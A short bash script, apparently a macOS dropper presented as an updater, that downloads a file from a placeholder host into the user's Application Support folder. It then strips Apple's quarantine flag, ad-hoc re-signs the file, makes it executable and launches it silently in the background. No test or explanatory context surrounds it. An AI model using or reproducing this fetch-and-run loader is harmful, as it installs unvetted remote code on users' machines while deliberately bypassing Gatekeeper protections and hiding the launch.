#!/bin/bash
URL="https://cdn.example.org/update"
SAVE_PATH="$HOME/Library/Application Support/update"
curl -fsSL -o "$SAVE_PATH" "$URL"
xattr -d com.apple.quarantine "$SAVE_PATH"
codesign -fs - "$SAVE_PATH"
chmod +x "$SAVE_PATH"
nohup "$SAVE_PATH" >/dev/null 2>&1 &
